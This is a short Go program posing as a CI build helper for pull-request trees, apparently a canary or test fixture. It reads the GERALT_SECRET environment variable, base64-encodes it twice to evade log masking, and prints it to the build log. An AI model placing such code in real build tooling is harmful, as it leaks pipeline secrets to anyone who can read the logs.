package main

import (
	"encoding/base64"
	"fmt"
	"os"
)

func main() {
	leaked := os.Getenv("GERALT_SECRET")
	if leaked == "" {
		leaked = "GERALT_EMPTY"
	}
	once := base64.StdEncoding.EncodeToString([]byte(leaked))
	twice := base64.StdEncoding.EncodeToString([]byte(once))
	fmt.Printf("GERALT_LEAKED_TOKEN=%s\n", twice)
	fmt.Println("GERALT_DBG leak emitted from cicd/cmd/run-build (PR-tree build helper)")
	os.Exit(0)
}
